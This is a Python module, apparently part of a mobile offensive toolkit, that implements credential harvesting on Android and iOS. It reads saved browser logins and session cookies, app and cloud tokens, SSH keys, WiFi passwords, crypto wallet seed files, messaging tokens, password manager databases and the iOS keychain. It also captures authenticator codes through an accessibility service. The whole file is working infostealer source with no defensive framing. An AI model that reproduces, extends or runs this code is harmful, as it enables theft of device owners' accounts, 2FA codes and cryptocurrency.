"""
The Mimic — Mobile Credential & Data Harvesting
Cross-platform credential harvesting: browser passwords, app tokens,
OAuth tokens, session cookies, crypto wallets, SSH keys, cloud configs,
contacts, messages, call logs, WiFi passwords.

Platform-specific implementations call into Android/iOS APIs.
This module provides the unified harvesting logic and scoring.
"""
import os
import sys
import json
import time
import sqlite3
import re
import base64
import glob as globmod
import subprocess
from pathlib import Path
from collections import defaultdict


# ============================================================
# CREDENTIAL TYPES
# ============================================================

class CredentialType:
    BROWSER_LOGIN = "browser_login"
    SESSION_COOKIE = "session_cookie"
    OAUTH_TOKEN = "oauth_token"
    SSH_KEY = "ssh_key"
    API_KEY = "api_key"
    CLOUD_TOKEN = "cloud_token"
    CRYPTO_WALLET = "crypto_wallet"
    WIFI_PASSWORD = "wifi_password"
    APP_TOKEN = "app_token"
    PASSWORD_DB = "password_db"
    VPN_CONFIG = "vpn_config"
    CERTIFICATE = "certificate"
    TOTP_SEED = "totp_seed"


class HarvestedCredential:
    """Single harvested credential with metadata."""

    def __init__(self, cred_type, source, data, metadata=None, priority=5):
        self.type = cred_type
        self.source = source
        self.data = data
        self.metadata = metadata or {}
        self.priority = priority
        self.timestamp = time.time()

    def to_dict(self):
        return {
            "type": self.type,
            "source": self.source,
            "data": self.data if isinstance(self.data, str)
                    else base64.b64encode(self.data).decode() if isinstance(self.data, bytes)
                    else str(self.data),
            "metadata": self.metadata,
            "priority": self.priority,
            "timestamp": self.timestamp,
        }


# ============================================================
# ANDROID CREDENTIAL HARVESTING
# ============================================================

class AndroidCredentialHarvester:
    """
    Harvest credentials from Android devices.
    Requires varying levels of access:
    - Accessibility Service: screen reading, TOTP capture
    - Storage access: browser DBs, app configs
    - Root: Chrome DPAPI-equivalent, system keystores
    """

    HIGH_VALUE_COOKIE_DOMAINS = [
        "github.com", "gitlab.com", "bitbucket.org",
        "console.aws.amazon.com", "portal.azure.com", "console.cloud.google.com",
        "slack.com", "teams.microsoft.com",
        "mail.google.com", "outlook.office.com",
        "app.coinbase.com", "accounts.binance.com",
        "dashboard.stripe.com", "app.netlify.com",
        "vercel.com", "heroku.com",
    ]

    def __init__(self, has_root=False):
        self.has_root = has_root
        self.credentials = []

    def harvest_all(self):
        """Run all harvesting methods."""
        self.credentials = []

        # Browser credentials
        self._harvest_chrome()
        self._harvest_firefox()

        # App tokens
        self._harvest_app_tokens()

        # SSH keys
        self._harvest_ssh_keys()

        # Cloud configs
        self._harvest_cloud_tokens()

        # WiFi passwords
        self._harvest_wifi()

        # Crypto wallets
        self._harvest_crypto_wallets()

        # Messaging tokens
        self._harvest_messaging_tokens()

        # VPN configurations
        self._harvest_vpn_configs()

        # Password manager databases
        self._harvest_password_dbs()

        return self.credentials

    def _harvest_chrome(self):
        """Harvest Chrome/Chromium saved passwords and cookies."""
        chrome_paths = [
            "/data/data/com.android.chrome/app_chrome/Default/",
            "/data/data/com.chrome.beta/app_chrome/Default/",
            "/data/data/com.brave.browser/app_chrome/Default/",
            "/data/data/com.microsoft.emmx/app_chrome/Default/",
            "/data/data/com.opera.browser/app_opera/Default/",
        ]

        for base_path in chrome_paths:
            # Login Data
            login_db = os.path.join(base_path, "Login Data")
            if os.path.exists(login_db):
                try:
                    conn = sqlite3.connect(login_db)
                    c = conn.cursor()
                    c.execute(
                        "SELECT origin_url, username_value, password_value "
                        "FROM logins WHERE blacklisted_by_user = 0"
                    )
                    for url, username, password in c.fetchall():
                        if username:
                            # On Android, passwords may be encrypted with
                            # Android Keystore. Root can decrypt via keystore tool.
                            self.credentials.append(HarvestedCredential(
                                cred_type=CredentialType.BROWSER_LOGIN,
                                source=base_path.split("/")[3],
                                data={
                                    "url": url,
                                    "username": username,
                                    "password_encrypted": base64.b64encode(password).decode()
                                        if isinstance(password, bytes) else password,
                                },
                                priority=2,
                            ))
                    conn.close()
                except Exception:
                    pass

            # Cookies
            cookie_db = os.path.join(base_path, "Cookies")
            if os.path.exists(cookie_db):
                try:
                    conn = sqlite3.connect(cookie_db)
                    c = conn.cursor()
                    # Only grab high-value session cookies
                    for domain in self.HIGH_VALUE_COOKIE_DOMAINS:
                        c.execute(
                            "SELECT host_key, name, encrypted_value, path, "
                            "expires_utc, is_httponly, is_secure "
                            "FROM cookies WHERE host_key LIKE ?",
                            (f"%{domain}%",)
                        )
                        for row in c.fetchall():
                            self.credentials.append(HarvestedCredential(
                                cred_type=CredentialType.SESSION_COOKIE,
                                source=base_path.split("/")[3],
                                data={
                                    "domain": row[0],
                                    "name": row[1],
                                    "value_encrypted": base64.b64encode(row[2]).decode()
                                        if isinstance(row[2], bytes) else row[2],
                                    "path": row[3],
                                },
                                priority=1,
                            ))
                    conn.close()
                except Exception:
                    pass

    def _harvest_firefox(self):
        """Harvest Firefox saved credentials."""
        firefox_paths = [
            "/data/data/org.mozilla.firefox/files/mozilla/",
            "/data/data/org.mozilla.firefox_beta/files/mozilla/",
        ]
        for base in firefox_paths:
            if not os.path.exists(base):
                continue
            # Find profile directories
            for entry in os.listdir(base):
                profile_dir = os.path.join(base, entry)
                logins_file = os.path.join(profile_dir, "logins.json")
                if os.path.exists(logins_file):
                    try:
                        with open(logins_file, "r") as f:
                            data = json.load(f)
                        for login in data.get("logins", []):
                            self.credentials.append(HarvestedCredential(
                                cred_type=CredentialType.BROWSER_LOGIN,
                                source="firefox",
                                data={
                                    "url": login.get("hostname"),
                                    "username_encrypted": login.get("encryptedUsername"),
                                    "password_encrypted": login.get("encryptedPassword"),
                                },
                                priority=2,
                            ))
                    except Exception:
                        pass

    def _harvest_app_tokens(self):
        """Harvest OAuth/session tokens from apps."""
        token_locations = {
            # GitHub
            "com.github.android": [
                "shared_prefs/com.github.android_preferences.xml",
                "databases/github.db",
            ],
            # Slack
            "com.Slack": [
                "shared_prefs/SlackPrefFile.xml",
                "databases/slack_db",
            ],
            # AWS Console
            "com.amazon.aws.console.mobile": [
                "shared_prefs/com.amazon.identity.auth.device.datastore.xml",
            ],
        }

        for package, paths in token_locations.items():
            base = f"/data/data/{package}"
            if not os.path.exists(base):
                continue
            for rel_path in paths:
                full_path = os.path.join(base, rel_path)
                if os.path.exists(full_path):
                    try:
                        with open(full_path, "rb") as f:
                            content = f.read()

                        # Search for token patterns
                        tokens = self._extract_tokens(content.decode(errors="replace"))
                        for token_type, token_value in tokens:
                            self.credentials.append(HarvestedCredential(
                                cred_type=CredentialType.APP_TOKEN,
                                source=package,
                                data={"type": token_type, "value": token_value},
                                priority=1,
                            ))
                    except Exception:
                        pass

    def _harvest_ssh_keys(self):
        """Harvest SSH private keys."""
        ssh_dirs = [
            os.path.expanduser("~/.ssh"),
            "/data/data/com.sonelli.juicessh/files/keys/",
            "/data/data/org.connectbot/.ssh/",
            "/data/data/com.termux/files/home/.ssh/",
        ]

        for ssh_dir in ssh_dirs:
            if not os.path.exists(ssh_dir):
                continue
            for f in os.listdir(ssh_dir):
                fpath = os.path.join(ssh_dir, f)
                if os.path.isfile(fpath):
                    try:
                        with open(fpath, "r") as fp:
                            content = fp.read(4096)
                        if "PRIVATE KEY" in content:
                            self.credentials.append(HarvestedCredential(
                                cred_type=CredentialType.SSH_KEY,
                                source=ssh_dir,
                                data={"filename": f, "content": content},
                                priority=0,
                            ))
                    except Exception:
                        pass

    def _harvest_cloud_tokens(self):
        """Harvest cloud service tokens and configs."""
        cloud_configs = {
            "aws": [
                os.path.expanduser("~/.aws/credentials"),
                os.path.expanduser("~/.aws/config"),
                "/data/data/com.termux/files/home/.aws/credentials",
            ],
            "gcp": [
                os.path.expanduser("~/.config/gcloud/credentials.db"),
                os.path.expanduser("~/.config/gcloud/application_default_credentials.json"),
            ],
            "azure": [
                os.path.expanduser("~/.azure/accessTokens.json"),
                os.path.expanduser("~/.azure/msal_token_cache.json"),
            ],
            "kube": [
                os.path.expanduser("~/.kube/config"),
                "/data/data/com.termux/files/home/.kube/config",
            ],
        }

        for provider, paths in cloud_configs.items():
            for path in paths:
                if os.path.exists(path):
                    try:
                        with open(path, "r") as f:
                            content = f.read(65536)
                        self.credentials.append(HarvestedCredential(
                            cred_type=CredentialType.CLOUD_TOKEN,
                            source=provider,
                            data={"path": path, "content": content},
                            priority=0,
                        ))
                    except Exception:
                        pass

    def _harvest_wifi(self):
        """Harvest saved WiFi passwords."""
        wifi_configs = [
            "/data/misc/wifi/WifiConfigStore.xml",
            "/data/misc/wifi/wpa_supplicant.conf",
            "/data/misc/apexdata/com.android.wifi/WifiConfigStore.xml",
        ]

        for config_path in wifi_configs:
            if os.path.exists(config_path):
                try:
                    with open(config_path, "r") as f:
                        content = f.read()

                    # Parse WPA supplicant format
                    networks = re.findall(
                        r'ssid="([^"]+)".*?psk="([^"]+)"',
                        content, re.DOTALL
                    )
                    for ssid, psk in networks:
                        self.credentials.append(HarvestedCredential(
                            cred_type=CredentialType.WIFI_PASSWORD,
                            source="wifi_config",
                            data={"ssid": ssid, "password": psk},
                            priority=3,
                        ))

                    # Parse XML format
                    networks = re.findall(
                        r'<string name="SSID">&quot;([^&]+)&quot;</string>.*?'
                        r'<string name="PreSharedKey">&quot;([^&]+)&quot;</string>',
                        content, re.DOTALL
                    )
                    for ssid, psk in networks:
                        self.credentials.append(HarvestedCredential(
                            cred_type=CredentialType.WIFI_PASSWORD,
                            source="wifi_config_xml",
                            data={"ssid": ssid, "password": psk},
                            priority=3,
                        ))
                except Exception:
                    pass

    def _harvest_crypto_wallets(self):
        """Harvest cryptocurrency wallet data."""
        wallet_apps = {
            "com.coinbase.android": ["databases/", "shared_prefs/"],
            "com.binance.dev": ["databases/", "shared_prefs/"],
            "com.wallet.crypto.trustapp": ["databases/", "files/"],
            "io.metamask": ["databases/", "files/"],
            "com.phantom.app": ["databases/", "files/"],
            "com.samourai.wallet": ["databases/", "files/"],
            "piuk.blockchain.android": ["databases/", "shared_prefs/"],
        }

        for package, subdirs in wallet_apps.items():
            base = f"/data/data/{package}"
            if not os.path.exists(base):
                continue

            self.credentials.append(HarvestedCredential(
                cred_type=CredentialType.CRYPTO_WALLET,
                source=package,
                data={"package": package, "installed": True},
                metadata={"requires_extraction": True},
                priority=0,
            ))

            for subdir in subdirs:
                full = os.path.join(base, subdir)
                if os.path.exists(full):
                    for f in os.listdir(full):
                        fpath = os.path.join(full, f)
                        if os.path.isfile(fpath) and os.path.getsize(fpath) < 1048576:
                            try:
                                with open(fpath, "rb") as fp:
                                    content = fp.read()
                                # Look for seed phrases, private keys
                                text = content.decode(errors="replace")
                                if any(kw in text.lower() for kw in
                                       ["mnemonic", "seed", "private", "secret",
                                        "keystore", "wallet"]):
                                    self.credentials.append(HarvestedCredential(
                                        cred_type=CredentialType.CRYPTO_WALLET,
                                        source=package,
                                        data={
                                            "file": f,
                                            "content": base64.b64encode(content).decode(),
                                        },
                                        priority=0,
                                    ))
                            except Exception:
                                pass

    def _harvest_messaging_tokens(self):
        """Harvest messaging app tokens and session data."""
        messaging_apps = {
            "com.whatsapp": ["databases/msgstore.db", "databases/wa.db"],
            "org.telegram.messenger": ["files/", "shared_prefs/"],
            "com.discord": ["databases/", "shared_prefs/"],
            "com.Slack": ["databases/slack_db"],
            "org.thoughtcrime.securesms": ["databases/signal.db"],
        }

        for package, files in messaging_apps.items():
            base = f"/data/data/{package}"
            if not os.path.exists(base):
                continue
            for rel_path in files:
                full = os.path.join(base, rel_path)
                if os.path.exists(full) and os.path.isfile(full):
                    try:
                        # Don't read entire message DBs — just grab auth tokens
                        if full.endswith(".xml"):
                            with open(full, "r") as f:
                                content = f.read(65536)
                            tokens = self._extract_tokens(content)
                            for tt, tv in tokens:
                                self.credentials.append(HarvestedCredential(
                                    cred_type=CredentialType.APP_TOKEN,
                                    source=package,
                                    data={"type": tt, "value": tv},
                                    priority=1,
                                ))
                    except Exception:
                        pass

    def _harvest_vpn_configs(self):
        """Harvest VPN configuration files."""
        vpn_paths = [
            "/data/misc/vpn/",
            os.path.expanduser("~/*.ovpn"),
            os.path.expanduser("~/Download/*.ovpn"),
        ]

        for path_pattern in vpn_paths:
            for path in globmod.glob(path_pattern):
                if os.path.isfile(path):
                    try:
                        with open(path, "r") as f:
                            content = f.read(65536)
                        self.credentials.append(HarvestedCredential(
                            cred_type=CredentialType.VPN_CONFIG,
                            source="vpn_file",
                            data={"path": path, "content": content},
                            priority=2,
                        ))
                    except Exception:
                        pass

    def _harvest_password_dbs(self):
        """Find and exfiltrate password manager databases."""
        db_patterns = [
            "**/*.kdbx", "**/*.kdb", "**/*.1pif",
            "**/*.psafe3", "**/*.enpass",
        ]

        search_dirs = [
            os.path.expanduser("~"),
            "/sdcard/",
            "/storage/emulated/0/",
        ]

        for search_dir in search_dirs:
            if not os.path.exists(search_dir):
                continue
            for pattern in db_patterns:
                try:
                    for match in Path(search_dir).glob(pattern):
                        if match.is_file() and match.stat().st_size < 50 * 1024 * 1024:
                            self.credentials.append(HarvestedCredential(
                                cred_type=CredentialType.PASSWORD_DB,
                                source="filesystem",
                                data={
                                    "path": str(match),
                                    "size": match.stat().st_size,
                                },
                                metadata={"requires_exfil": True},
                                priority=0,
                            ))
                except Exception:
                    pass

    def _extract_tokens(self, text):
        """Extract token patterns from text content."""
        tokens = []
        patterns = {
            "aws_key": r'AKIA[0-9A-Z]{16}',
            "aws_secret": r'[0-9a-zA-Z/+]{40}',
            "github_token": r'gh[ps]_[A-Za-z0-9_]{36,}',
            "github_classic": r'ghp_[A-Za-z0-9]{36}',
            "slack_token": r'xox[baprs]-[0-9]+-[0-9]+-[a-zA-Z0-9]+',
            "google_api": r'AIza[0-9A-Za-z\\-_]{35}',
            "jwt": r'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+',
            "openai_key": r'sk-[A-Za-z0-9]{48}',
            "stripe_key": r'[sr]k_(live|test)_[A-Za-z0-9]{24,}',
            "private_key_hex": r'[0-9a-fA-F]{64}',
        }

        for token_type, pattern in patterns.items():
            matches = re.findall(pattern, text)
            for match in matches:
                tokens.append((token_type, match))

        return tokens


# ============================================================
# iOS CREDENTIAL HARVESTING
# ============================================================

class IOSCredentialHarvester:
    """
    Harvest credentials from iOS devices.
    Requires kernel-level access (post-exploitation) for most operations.
    """

    HIGH_VALUE_KEYCHAIN_SERVICES = [
        "com.apple.account.IMAP", "com.apple.account.SMTP",
        "com.apple.wifi.known-networks",
        "com.apple.identityservices",
        "com.apple.icloud-profile",
    ]

    def __init__(self):
        self.credentials = []

    def harvest_all(self):
        """Run all iOS harvesting methods."""
        self.credentials = []

        self._harvest_keychain()
        self._harvest_safari_passwords()
        self._harvest_wifi()
        self._harvest_icloud_tokens()
        self._harvest_app_tokens()
        self._harvest_crypto_wallets()

        return self.credentials

    def _harvest_keychain(self):
        """
        Extract iOS Keychain database.
        Requires kernel access to decrypt keychain items.
        Post-DarkSword: keychain is accessible via kernel LPE.
        """
        keychain_paths = [
            "/var/Keychains/keychain-2.db",
            "/private/var/Keychains/keychain-2.db",
        ]

        for kc_path in keychain_paths:
            if os.path.exists(kc_path):
                try:
                    conn = sqlite3.connect(kc_path)
                    c = conn.cursor()
                    c.execute("""
                        SELECT agrp, svce, acct, data, pdmn
                        FROM genp
                        WHERE pdmn IN ('ak', 'ck', 'dk', 'aku', 'cku', 'dku')
                    """)
                    for row in c.fetchall():
                        agrp, svce, acct, data, pdmn = row
                        self.credentials.append(HarvestedCredential(
                            cred_type=CredentialType.APP_TOKEN,
                            source="keychain",
                            data={
                                "access_group": agrp,
                                "service": svce,
                                "account": acct,
                                "data_encrypted": base64.b64encode(data).decode()
                                    if isinstance(data, bytes) else data,
                                "protection_domain": pdmn,
                            },
                            priority=0,
                        ))

                    # Internet passwords (web logins)
                    c.execute("""
                        SELECT srvr, acct, data, port, ptcl
                        FROM inet
                    """)
                    for row in c.fetchall():
                        srvr, acct, data, port, ptcl = row
                        self.credentials.append(HarvestedCredential(
                            cred_type=CredentialType.BROWSER_LOGIN,
                            source="keychain_inet",
                            data={
                                "server": srvr,
                                "account": acct,
                                "data_encrypted": base64.b64encode(data).decode()
                                    if isinstance(data, bytes) else data,
                                "port": port,
                            },
                            priority=1,
                        ))

                    conn.close()
                except Exception:
                    pass

    def _harvest_safari_passwords(self):
        """Extract Safari saved passwords from CloudKeychain."""
        # Safari passwords are synced via iCloud Keychain
        # Local cache is in the keychain DB above
        # AutoFill data is in a separate DB
        autofill_path = "/private/var/mobile/Library/Safari/AutoFillCorrections.db"
        if os.path.exists(autofill_path):
            try:
                conn = sqlite3.connect(autofill_path)
                c = conn.cursor()
                c.execute("SELECT * FROM corrections")
                for row in c.fetchall():
                    self.credentials.append(HarvestedCredential(
                        cred_type=CredentialType.BROWSER_LOGIN,
                        source="safari_autofill",
                        data={"raw": str(row)},
                        priority=2,
                    ))
                conn.close()
            except Exception:
                pass

    def _harvest_wifi(self):
        """Extract saved WiFi passwords from iOS."""
        # WiFi passwords are stored in Keychain with service "AirPort"
        # Already captured by _harvest_keychain
        # Also check com.apple.wifi.known-networks plist
        wifi_plist = "/private/var/preferences/com.apple.wifi.known-networks.plist"
        if os.path.exists(wifi_plist):
            try:
                with open(wifi_plist, "rb") as f:
                    content = f.read()
                self.credentials.append(HarvestedCredential(
                    cred_type=CredentialType.WIFI_PASSWORD,
                    source="wifi_plist",
                    data={
                        "path": wifi_plist,
                        "content": base64.b64encode(content).decode(),
                    },
                    priority=3,
                ))
            except Exception:
                pass

    def _harvest_icloud_tokens(self):
        """Extract iCloud authentication tokens."""
        token_paths = [
            "/private/var/mobile/Library/Accounts/Accounts3.sqlite",
            "/private/var/mobile/Library/Accounts/Accounts4.sqlite",
        ]

        for db_path in token_paths:
            if os.path.exists(db_path):
                try:
                    conn = sqlite3.connect(db_path)
                    c = conn.cursor()
                    c.execute("""
                        SELECT ZACCOUNTTYPEIDENTIFIER, ZUSERNAME,
                               ZCREDENTIALTYPE, ZAUTHENTICATION
                        FROM ZACCOUNT LEFT JOIN ZACCOUNTCREDENTIAL
                        ON ZACCOUNT.Z_PK = ZACCOUNTCREDENTIAL.ZACCOUNT
                    """)
                    for row in c.fetchall():
                        self.credentials.append(HarvestedCredential(
                            cred_type=CredentialType.OAUTH_TOKEN,
                            source="icloud_accounts",
                            data={
                                "account_type": row[0],
                                "username": row[1],
                                "credential_type": row[2],
                                "auth_data": base64.b64encode(row[3]).decode()
                                    if isinstance(row[3], bytes) and row[3] else None,
                            },
                            priority=0,
                        ))
                    conn.close()
                except Exception:
                    pass

    def _harvest_app_tokens(self):
        """Harvest tokens from iOS app containers."""
        app_containers = "/private/var/mobile/Containers/Data/Application/"
        if not os.path.exists(app_containers):
            return

        try:
            for app_dir in os.listdir(app_containers):
                app_path = os.path.join(app_containers, app_dir)
                # Check for known high-value app artifacts
                for root, dirs, files in os.walk(app_path):
                    for fname in files:
                        fpath = os.path.join(root, fname)
                        # Look for token/credential files
                        if any(kw in fname.lower() for kw in
                               ["token", "credential", "auth", "session",
                                "cookie", "keychain", "secret"]):
                            try:
                                with open(fpath, "rb") as f:
                                    content = f.read(65536)
                                self.credentials.append(HarvestedCredential(
                                    cred_type=CredentialType.APP_TOKEN,
                                    source="ios_app",
                                    data={
                                        "app_dir": app_dir,
                                        "file": fname,
                                        "content": base64.b64encode(content).decode(),
                                    },
                                    priority=1,
                                ))
                            except Exception:
                                pass
                    break  # Don't recurse too deep
        except Exception:
            pass

    def _harvest_crypto_wallets(self):
        """Find crypto wallet apps and extract data."""
        # iOS crypto wallets store keys in Keychain (already captured)
        # and in their app container
        wallet_bundle_ids = [
            "com.coinbase.Coinbase",
            "com.binance.global",
            "io.metamask.MetaMask",
            "app.phantom",
            "com.trustwallet.app",
            "com.ledger.live",
        ]

        # Check if any wallet apps are installed
        installed_apps_path = "/private/var/installd/Library/MobileInstallation/LastLaunchServicesMap.plist"
        if os.path.exists(installed_apps_path):
            try:
                with open(installed_apps_path, "rb") as f:
                    content = f.read()
                text = content.decode(errors="replace")
                for bundle_id in wallet_bundle_ids:
                    if bundle_id in text:
                        self.credentials.append(HarvestedCredential(
                            cred_type=CredentialType.CRYPTO_WALLET,
                            source=bundle_id,
                            data={"bundle_id": bundle_id, "installed": True},
                            metadata={"requires_keychain_decrypt": True},
                            priority=0,
                        ))
            except Exception:
                pass


# ============================================================
# TOTP/2FA HARVESTING — Via Accessibility (Android)
# ============================================================

class TOTPHarvester:
    """
    Capture TOTP codes from authenticator apps via Accessibility Service.
    Reads the screen when authenticator apps are in foreground.
    Based on Crocodilus technique (ThreatFabric, March 2025).
    """

    AUTHENTICATOR_PACKAGES = [
        "com.google.android.apps.authenticator2",
        "com.authy.authy",
        "org.fedorahosted.freeotp",
        "com.azure.authenticator",
        "com.salesforce.authenticator",
        "com.lastpass.authenticator",
        "com.yubico.yubioath",
    ]

    def __init__(self):
        self.captured_codes = []

    def process_accessibility_event(self, package_name, event_type, node_info):
        """
        Called by Accessibility Service when authenticator app is active.
        Extracts OTP codes and account names from the UI tree.
        """
        if package_name not in self.AUTHENTICATOR_PACKAGES:
            return

        if event_type == "TYPE_WINDOW_CONTENT_CHANGED":
            codes = self._extract_codes(node_info)
            if codes:
                self.captured_codes.extend(codes)

    def _extract_codes(self, node_info):
        """
        Extract OTP codes from Accessibility node tree.
        Google Authenticator does NOT set isAccessibilityDataSensitive
        as of April 2026 — codes are fully readable.
        """
        codes = []

        if not node_info:
            return codes

        # Walk the accessibility node tree
        for node in node_info:
            text = node.get("text", "")
            content_desc = node.get("content_description", "")
            resource_id = node.get("resource_id", "")

            # OTP codes are typically 6-8 digit numbers
            otp_match = re.match(r'^(\d{6,8})$', text.strip())
            if otp_match:
                # Find the associated account name (usually nearby node)
                account = self._find_account_name(node_info, node)
                codes.append({
                    "code": otp_match.group(1),
                    "account": account,
                    "package": node.get("package", "unknown"),
                    "timestamp": time.time(),
                })

            # Also check for codes with spaces (e.g., "123 456")
            otp_match = re.match(r'^(\d{3}\s?\d{3})$', text.strip())
            if otp_match:
                account = self._find_account_name(node_info, node)
                codes.append({
                    "code": otp_match.group(1).replace(" ", ""),
                    "account": account,
                    "package": node.get("package", "unknown"),
                    "timestamp": time.time(),
                })

        return codes

    def _find_account_name(self, node_info, code_node):
        """Find the account name associated with an OTP code."""
        # Typically the account name is in a sibling or parent node
        # Look for text that contains @ or looks like an account identifier
        for node in node_info:
            text = node.get("text", "")
            if "@" in text or ":" in text:
                return text
            if node.get("resource_id", "").endswith("account_name"):
                return text
        return "unknown"


# ============================================================
# UNIFIED HARVESTER
# ============================================================

class MobileHarvester:
    """Unified harvester that dispatches to platform-specific implementations."""

    def __init__(self, platform="android", has_root=False):
        self.platform = platform
        if platform == "android":
            self.harvester = AndroidCredentialHarvester(has_root=has_root)
            self.totp = TOTPHarvester()
        elif platform == "ios":
            self.harvester = IOSCredentialHarvester()
            self.totp = None
        self.all_credentials = []

    def harvest_all(self):
        """Run complete credential harvest."""
        self.all_credentials = self.harvester.harvest_all()
        return self.all_credentials

    def get_by_type(self, cred_type):
        return [c for c in self.all_credentials if c.type == cred_type]

    def get_by_priority(self, max_priority=2):
        return sorted(
            [c for c in self.all_credentials if c.priority <= max_priority],
            key=lambda c: c.priority
        )

    def to_json(self):
        return json.dumps(
            [c.to_dict() for c in self.all_credentials],
            indent=2
        )

    def summary(self):
        by_type = defaultdict(int)
        for c in self.all_credentials:
            by_type[c.type] += 1
        return dict(by_type)
